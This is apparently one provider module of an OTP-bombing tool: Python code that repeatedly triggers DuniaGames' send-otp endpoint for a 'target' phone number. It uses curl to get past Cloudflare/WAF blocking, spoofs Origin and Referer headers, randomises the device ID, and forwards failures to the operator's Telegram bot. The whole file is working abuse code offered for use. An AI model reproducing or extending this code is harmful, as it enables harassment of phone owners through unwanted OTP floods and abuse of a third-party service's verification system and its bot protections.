"""Provider DuniaGames – kirim OTP via cURL (Bypass Cloudflare TLS)."""
from __future__ import annotations

import json
import os
import re
import subprocess
import uuid
import warnings

import requests

warnings.filterwarnings(
    "ignore",
    message="Unable to find acceptable character detection dependency",
)

BASE = "https://api.duniagames.co.id"
SEND_PATH = "/api/user/api/v2/user/send-otp"


def _send_telegram_error(error_msg: str, mobile: str) -> None:
    token = os.getenv("TG_BOT_TOKEN")
    chat_id = os.getenv("TG_CHAT_ID")
    
    if not token or not chat_id:
        return

    if len(error_msg) > 3000:
        error_msg = error_msg[:3000] + "\n... (Pesan dipotong)"

    text = (
        f"🚨 *DuniaGames OTP Error*\n\n"
        f"👤 *Target*: `{mobile}`\n"
        f"⚠️ *Error*: `{error_msg}`"
    )
    
    url = f"https://api.telegram.org/bot{token}/sendMessage"
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "Markdown"}
    
    try:
        requests.post(url, json=payload, timeout=15)
    except Exception:
        pass


def _format_phones(mobile: str) -> tuple[str, str]:
    """Bersihkan semua karakter non-angka, lalu format ke +62 dan 62."""
    clean_phone = re.sub(r"\D", "", mobile)
    if clean_phone.startswith("0"):
        clean_phone = clean_phone[1:]
    elif clean_phone.startswith("62"):
        clean_phone = clean_phone[2:]
        
    return f"+62{clean_phone}", f"62{clean_phone}"


def send_otp(mobile: str) -> bool:
    """Kirim OTP ke *mobile* via DuniaGames menggunakan cURL native."""
    try:
        phone_plus, phone_62 = _format_phones(mobile)
        # Kita pakai UUID statis dulu untuk ngetes, kalau berhasil baru kita acak
        device_id = str(uuid.uuid4())
        
        # PENTING: Buat string JSON PADAT tanpa spasi (persis seperti --data-raw manual)
        payload_str = f'{{"phoneNumber":"{phone_plus}","userName":"{phone_62}"}}'

        # Membangun perintah cURL
        curl_cmd = [
            "curl", "-sS", "-X", "POST", f"{BASE}{SEND_PATH}",
            "-H", "Content-Type: application/json",
            "-H", "Origin: https://duniagames.co.id",
            "-H", "Referer: https://duniagames.co.id/",
            "-H", f"x-device: {device_id}",
            "--data-raw", payload_str
        ]

        # Tampilkan perintah asli yang dieksekusi ke terminal
        print(f"\n  \033[1;90m[EXEC] {' '.join(curl_cmd)}\033[0m")

        # Jalankan cURL
        result = subprocess.run(curl_cmd, capture_output=True, text=True, timeout=15)
        
        res_text = result.stdout.strip()
        err_text = result.stderr.strip()
        
        # Tampilkan output mentah server ke terminal
        print(f"  \033[1;90m[RAW OUTPUT]: {res_text[:200]}\033[0m")
        if err_text:
            print(f"  \033[1;91m[CURL ERROR]: {err_text}\033[0m")

        if not res_text:
            _send_telegram_error("Respons kosong dari server (Cek koneksi Instabox).", mobile)
            return False

        # Coba parsing JSON
        try:
            res = json.loads(res_text)
            code = res.get("code")
            msg = str(res.get("message", "")).lower()
            
            if code == 0 or "success" in msg:
                print("\n  \033[1;92m[DEBUG] DuniaGames: OTP Berhasil Dikirim!\033[0m")
                return True
                
            error_msg = f"Server menolak: {res.get('message', res_text[:100])}"
            
        except ValueError:
            error_msg = f"Bukan JSON (Diblokir WAF): {res_text[:150]}"

        _send_telegram_error(error_msg, mobile)
        return False

    except subprocess.TimeoutExpired:
        _send_telegram_error("cURL Timeout: Server tidak merespons dalam 15 detik.", mobile)
        return False
    except Exception as exc:
        error_msg = f"{type(exc).__name__}: {exc}"
        _send_telegram_error(error_msg, mobile)
        return False